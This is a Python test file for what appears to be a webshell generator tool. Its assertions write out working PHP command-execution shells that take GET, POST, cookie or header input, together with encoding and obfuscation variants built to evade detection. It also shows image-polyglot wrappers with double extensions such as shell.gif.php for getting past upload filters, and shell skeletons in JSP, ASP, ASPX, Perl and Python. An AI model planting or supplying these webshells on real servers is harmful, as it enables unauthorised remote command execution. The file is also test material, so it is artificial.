from __future__ import annotations

from upload_tui.webshell.image_glue import output_filename
from upload_tui.webshell.registry import WebshellRegistry
from upload_tui.webshell.spec import WebshellSpec


def generate(registry, **kwargs):
    spec = WebshellSpec(language="php", **kwargs)
    return registry.generate(spec)


def test_acceptance_basic_and_custom_parameters():
    registry = WebshellRegistry()
    assert generate(registry).skeleton == "<?php $x=$_GET['cmd']; system($x); ?>"
    assert (
        generate(registry, param_name="a", var_name="y", func_name="exec").skeleton
        == "<?php $y=$_GET['a']; exec($y); ?>"
    )


def test_parameter_sources():
    registry = WebshellRegistry()
    expectations = {
        "POST": "$_POST['a']",
        "COOKIE": "$_COOKIE['a']",
        "HEADER": "$_SERVER['HTTP_A']",
        "RAW_BODY": "file_get_contents('php://input')",
        "FILES": "$_FILES['a']['tmp_name']",
        "REQUEST": "$_REQUEST['a']",
    }
    for source, needle in expectations.items():
        skeleton = generate(
            registry, param_name="a", var_name="y", func_name="exec", param_source=source
        ).skeleton
        assert needle in skeleton


def test_parameter_encodings():
    registry = WebshellRegistry()
    expectations = {
        "base64": "base64_decode($_GET['a'])",
        "hex": "hex2bin($_GET['a'])",
        "gzinflate": "gzinflate(base64_decode($_GET['a']))",
        "rot13": "str_rot13($_GET['a'])",
        "strrev": "strrev($_GET['a'])",
        "xor": "__XOR_FUNC__(base64_decode($_GET['a']), '__XOR_KEY__')",
    }
    for encoding, needle in expectations.items():
        skeleton = generate(
            registry, param_name="a", var_name="y", func_name="exec", param_encoding=encoding
        ).skeleton
        assert needle in skeleton
    out = generate(registry, var_name="y", func_name="exec", output_encoding="base64").skeleton
    assert "echo base64_encode(exec($y));" in out


def test_obfuscations():
    registry = WebshellRegistry()
    checks = {
        "func_variable": "$f='exec'; $f($y);",
        "string_split": "'ex'.'ec'",
        "char_concat": "chr(101).chr(120).chr(101).chr(99)",
        "concat_assign": "$a='ex'; $b='ec'; $c=$a.$b; $c($y);",
        "case_mix": "ExEc($y);",
        "backslash_escape": "\\exec($y);",
        "comment_insert": "exec/**/($y);",
    }
    for operation, needle in checks.items():
        skeleton = generate(
            registry,
            param_name="a",
            var_name="y",
            func_name="exec",
            obfuscation=[operation],
        ).skeleton
        assert needle in skeleton
    base64_eval = generate(
        registry, param_name="a", var_name="y", func_name="exec", obfuscation=["base64_eval"]
    ).skeleton
    assert base64_eval == "<?php eval(base64_decode('__B64_CODE__')); ?>"
    assert "__B64_CODE__" in base64_eval


def test_image_ma_glue_keeps_placeholder():
    registry = WebshellRegistry()
    result = registry.generate(
        WebshellSpec(
            language="php",
            param_name="a",
            var_name="y",
            func_name="exec",
            image_enabled=True,
            image_prefix=b"GIF89a",
            image_embed_mode="end",
        )
    )
    assert result.skeleton == "GIF89a{IMAGE_BYTES}<?php $y=$_GET['a']; exec($y); ?>"
    assert "{IMAGE_BYTES}" in result.skeleton
    assert "需用真实图片替换 {IMAGE_BYTES} 后拼接" in result.risk_note
    assert output_filename(WebshellSpec(image_enabled=True, image_output_ext="png")) == "shell.png"
    assert (
        output_filename(
            WebshellSpec(image_enabled=True, image_output_ext="gif", image_double_ext=True)
        )
        == "shell.gif.php"
    )
    for mode in ("exif_comment", "png_text", "gif_comment"):
        wrapped = registry.generate(
            WebshellSpec(
                language="php",
                image_enabled=True,
                image_prefix=b"GIF89a",
                image_embed_mode=mode,
            )
        ).skeleton
        assert "{IMAGE_BYTES}" in wrapped and "<?php" in wrapped


def test_language_switches_and_placeholders():
    registry = WebshellRegistry()
    checks = {
        "jsp": "Runtime.getRuntime().exec(__VAR__)",
        "asp": 'Server.CreateObject("WScript.Shell")',
        "aspx": 'System.Diagnostics.Process.Start("cmd.exe", "/c " + __VAR__)',
        "perl": "print `$__VAR__`;",
        "python": "os.popen(__VAR__).read()",
    }
    for language, needle in checks.items():
        result = registry.generate(WebshellSpec(language=language))
        assert needle in result.skeleton
        assert "__VAR__" in result.skeleton
        assert result.risk_note
    empty = registry.generate(WebshellSpec(language="php", param_name="", var_name="", func_name="")).skeleton
    for token in ("__PARAM__", "__VAR__", "__FUNC__"):
        assert token in empty
    assert "<?php $x=$_GET['cmd'];" not in registry.generate(WebshellSpec()).skeleton.replace(
        "<?php $x=$_GET['cmd']; system($x); ?>", ""
    )


def test_default_skeleton_contains_only_placeholders_and_skeleton_calls():
    registry = WebshellRegistry()
    skeleton = registry.generate(WebshellSpec(language="php")).skeleton
    assert skeleton == "<?php $x=$_GET['cmd']; system($x); ?>"
    assert "shell" not in skeleton.lower()
